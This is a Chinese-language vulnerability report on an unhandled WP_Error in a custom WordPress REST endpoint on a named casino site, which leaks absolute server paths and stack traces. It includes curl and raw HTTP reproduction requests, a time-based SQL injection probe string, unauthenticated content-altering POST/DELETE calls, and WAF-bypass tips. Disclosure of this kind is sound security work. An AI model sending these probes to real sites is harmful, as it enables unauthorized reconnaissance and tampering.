# WordPress 自研 REST 命名空间（cc/v1）回调未捕获 WP_Error → 500 响应明文泄露服务器绝对路径与完整调用栈

## 原理
cc/v1 命名空间的 REST 回调（主题 crowncoinscasino-child 的 parts/countries-taxonomy.php:624，函数 cc_handle_country_rest_request）在 country_code 校验失败时拿到 WP_Error 后未做 is_wp_error() 判断，直接按数组下标继续使用，PHP 抛 `Uncaught Error: Cannot use object of type WP_Error as array`。站点开启 debug 展示时，WordPress 的 500 响应在 JSON 的 data.error 里明文回显：
- message：完整异常文本 + Stack trace（含自研函数名 cc_handle_country_rest_request(Object(WP_Error))）；
- file / line：服务器绝对挂载路径 + 主题文件 + 行号（本靶：/dom823955/wp-content/themes/crowncoinscasino-child/parts/countries-taxonomy.php:624）。

## 前置条件
- 目标为 WordPress 且启用 cc/v1 自研 REST 命名空间（先 GET /wp-json 看 namespaces 是否含 cc/v1；dev/tempdev 同源部署同一插件）。
- 匿名即可触发，无需任何认证/Cookie/nonce。
- 触发点不止一个：POST /wp-json/cc/v1/fix/{cc} 与 DELETE /wp-json/cc/v1/country-footer/{cc} 走同一回调，均能触发（统一处理逻辑缺陷，非单点）。

## 复现

### ① 主判据：异常参数 → 500 + 绝对路径 + 栈
原始请求（2026-11-04 实测包）：
```
POST /wp-json/cc/v1/fix/ZY HTTP/1.1
Host: dev.crowncoinscasino.com
Content-Type: application/json

{"country_code":"ZY' AND SLEEP(6)-- -"}
```
curl 等价（任意不匹配的 country_code 都行，payload 内容无关紧要）：
```
curl -sk -X POST 'https://TARGET/wp-json/cc/v1/fix/ZY' \
  -H 'Content-Type: application/json' \
  --data '{"country_code":"ZYOVR"}'
```
→ HTTP 500（实测 1958B），body 截取：
```
{"code":"internal_server_error","data":{"status":500,"error":{"type":1,
"message":"Uncaught Error: Cannot use object of type WP_Error as array in /dom823955/wp-content/themes/crowncoinscasino-child/parts/countries-taxonomy.php:624\nStack trace:\n#0 ... cc_handle_country_rest_request(Object(WP_Error)) ...",
"file":"/dom823955/wp-content/themes/crowncoinscasino-child/parts/countries-taxonomy.php","line":624}}}
```

### ② 换方法/端点确认非单点
```
curl -sk -X DELETE 'https://TARGET/wp-json/cc/v1/country-footer/ZY' \
  -H 'Content-Type: application/json' --data '{"country_code":"ZYOVR"}'
```
→ HTTP 500（实测 1961B）同一堆栈；另一类 Accept 组合下还会出现 HTML 版 WordPress critical error 页（2681B）。

### ③ 对照组（证明 500 由异常参数触发，不是端点常态坏）
```
curl -sk -X POST 'https://TARGET/wp-json/cc/v1/fix/ZY' \
  -H 'Content-Type: application/json' --data '{}'
```
→ HTTP 200 `{"success":true,"country_code":"ZY","message":"Country content cleaned up successfully","data":{"id":"825","action":"cleaned_up","previous_content_length":24,"cleaned_content_length":24}}`

## 判据（什么样的回显算命中）
- HTTP 500 且 JSON 含 "internal_server_error"，data.error.message 命中 `Cannot use object of type WP_Error as array`；
- data.error.file 为服务器绝对路径（形如 /domXXXXXX/wp-content/themes/...），line 与 Stack trace 齐全 → 判定成立；
- 只有 500 无栈（HTML "There has been a critical error"）＝回调缺陷存在但目标关闭了 debug 展示，泄露面降级，不算命中本条完整形态。

## 失败时的常见原因
- 404 {"code":"rest_no_route"}：目标未启用 cc/v1 插件，或方法不对（fix 只认 POST、country-footer 只认 DELETE）。
- body/query 没带 country_code 或带了合法值 → 走正常分支 200，不触发；需要与 URL 占位符不匹配的值。
- WP_DEBUG 展示关闭：500 只回通用 critical error HTML，拿不到路径/栈。
- WAF 拦 ' AND SLEEP 类 payload：换普通不匹配串（ZYOVR）即可，触发条件只是「校验失败返回 WP_Error」，与 payload 语义无关。

## 价值与边界
- 泄露价值：服务器绝对挂载路径（/dom823955）、主题/子主题目录结构、自研函数名与行号——可用于后续按已知绝对路径探测文件、精确审计定位代码。
- 仅信息泄露 + 接口 500 功能异常，未取得数据或执行，定 low。
- 修复面：回调入口对 country_code 校验失败的 WP_Error 先 is_wp_error() 判断并提前返回。